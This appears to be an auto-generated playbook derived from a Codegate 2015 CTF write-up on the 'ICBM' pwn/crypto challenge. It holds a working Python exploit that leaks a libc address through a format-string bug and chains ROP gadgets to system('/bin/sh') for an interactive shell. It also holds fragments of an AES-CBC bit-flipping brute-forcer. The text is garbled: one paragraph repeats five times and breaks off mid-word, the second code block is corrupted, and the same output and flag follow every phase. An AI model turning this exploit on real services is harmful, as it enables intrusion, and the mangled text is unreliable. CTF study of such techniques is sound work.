# pwn1000 icbm

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A18B9D93FB5B6DE9`
> Repository: pwning/public-writeup
> Original path: codegate2015/pwn1000-icbm/writeup.md
> Source: https://github.com/pwning/public-writeup/blob/f335f8e27289ab8cc74a0bb76006b4c852e37af5/codegate2015/pwn1000-icbm/writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `aes`
**Platform:** Codegate 2015
**Difficulty:** 

## Description

ICBM starts out with a program with some trivial vulnerabilities. Wow, 1000 points for some simple ROP? Sounds good to me! We are kindly given a copy of the system libc. We have both a buffer overflow and a format string vuln, so we can just leak out a libc address and jump to system. Awesome! We get a shell and cat flag and... crap. Looks like it won't be that easy. We are told that we need to extract launch codes from the icbm server. The server is running on port 9990, and we get a copy of a "neutered" version. Like the first challenge, the code here is pretty simple. It reads in some data, AES-CBC decrypt it, and jumps to it. Since this is CBC mode, we know the first 16 bytes (the IV) ac

## Concept

ICBM starts out with a program with some trivial vulnerabilities. Wow, 1000 points for some simple ROP? Sounds good to me! We are kindly given a copy of the system libc. We have both a buffer overflow and a format string vuln, so we can just leak out a libc address and jump to system. Awesome! We get a shell and cat flag and... crap. Looks like it won't be that easy. We are told that we need to extract launch codes from the icbm server. The server is running on port 9990, and we get a copy of a "neutered" version. Like the first challenge, the code here is pretty simple. It reads in some data, AES-CBC decrypt it, and jumps to it. Since this is CBC mode, we know the first 16 bytes (the IV) ac

## Objective

Reproduce the documented solution for pwn1000 icbm and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- ICBM - Pwn + Crypto 1000 problem
- ICBM - Pwn + Crypto 1000 problem (command 2)
- ICBM - Pwn + Crypto 1000 problem (command 3)

## Tools

python, file, pycryptodome

## Phases

### analysis: ICBM - Pwn + Crypto 1000 problem

ICBM starts out with a program with some trivial vulnerabilities. Wow, 1000 points for some simple ROP? Sounds good to me! We are kindly given a copy of the system libc. We have both a buffer overflow and a format string vuln, so we can just leak out a libc address and jump to system. Awesome! We get a shell and cat flag and... crap. Looks like it won't be that easy. We are told that we need to extract launch codes from the icbm server. The server is running on port 9990, and we get a copy of a

```python
import struct
import socket
import sys

libc_system = 0x46183 #offset a bit to use rbx instead of rdi
libc_binsh = 0x17d87b

pop_rbx_rbp = 0x1f577

leak_start_to_base = 0x7ffff7dd59f0-0x7ffff7a14000

s = socket.create_connection(('{target_ip}',9991))

def readuntil(st):
  buf = ""
  while (st not in buf):
    buf += s.recv(1)
  return buf

print readuntil("> ")
s.send("%qx\n")

res = readuntil("> ")
leak = int(res.split("TODO")[0],16)
system = (leak - leak_start_to_base)+libc_system

binsh = (leak - leak_start_to_base)+libc_binsh

s.send("y\n")
s.send("-15\n")

for i in xrange(54):
  s.send("5\n")

pop_rbx_rbp += (leak - leak_start_to_base)

def send8(i):
  s.send(str(i&0xffffffff)+"\n")
  s.send(str(i>>32)+"\n")

send8(pop_rbx_rbp)
send8(binsh)
send8(binsh)
send8(system)

import telnetlib
t = telnetlib.Telnet()
t.sock = s
t.interact()
```

**Expected:** [BITS 64]
xor rax, rax
imul eax
mov rsi, rbp
mov dh, 0x10
syscall
...
In case you forgot the launch code:

purest_of_bodily_fluids

### analysis: ICBM - Pwn + Crypto 1000 problem (command 2)

ICBM starts out with a program with some trivial vulnerabilities. Wow, 1000 points for some simple ROP? Sounds good to me! We are kindly given a copy of the system libc. We have both a buffer overflow and a format string vuln, so we can just leak out a libc address and jump to system. Awesome! We get a shell and cat flag and... crap. Looks like it won't be that easy. We are told that we need to extract launch codes from the icbm server. The server is running on port 9990, and we get a copy of a

```python
def test(buf):
  s = socket.create_connection(('localhost',9990))
  s.recv(1024)
  s.sendall(buf.ljust(4096,"\x00"))
  t = time.time()
  while time.time() - t >8)+chr(i&0xff)

    if i%1024 == 0:
      print i

    if ttest(buf):
      print "w00t",buf.encode("hex")

      for pp in possibles:
        x = i^pp^0xffe5
        print "  ",ttest(sofar + chr(x>>8)+chr(x&0xff)),hex(pp)
      break
```

**Expected:** [BITS 64]
xor rax, rax
imul eax
mov rsi, rbp
mov dh, 0x10
syscall
...
In case you forgot the launch code:

purest_of_bodily_fluids

### analysis: ICBM - Pwn + Crypto 1000 problem (command 3)

ICBM starts out with a program with some trivial vulnerabilities. Wow, 1000 points for some simple ROP? Sounds good to me! We are kindly given a copy of the system libc. We have both a buffer overflow and a format string vuln, so we can just leak out a libc address and jump to system. Awesome! We get a shell and cat flag and... crap. Looks like it won't be that easy. We are told that we need to extract launch codes from the icbm server. The server is running on port 9990, and we get a copy of a

```python
def decode(sofar):
  for i in xrange(256):
    buf = sofar+chr(i)

    if ttest(buf):
      sofar = sofar[:-1] + chr(ord(sofar[-1])^0xff^0x90) + chr(i^0xff^0xe5)
      return sofar

  print "crap"
```

**Expected:** [BITS 64]
xor rax, rax
imul eax
mov rsi, rbp
mov dh, 0x10
syscall
...
In case you forgot the launch code:

purest_of_bodily_fluids

## Source

- Repository: `pwning/public-writeup`
- Path: `codegate2015/pwn1000-icbm/writeup.md`
- Commit: `f335f8e27289ab8cc74a0bb76006b4c852e37af5`
- URL: https://github.com/pwning/public-writeup/blob/f335f8e27289ab8cc74a0bb76006b4c852e37af5/codegate2015/pwn1000-icbm/writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
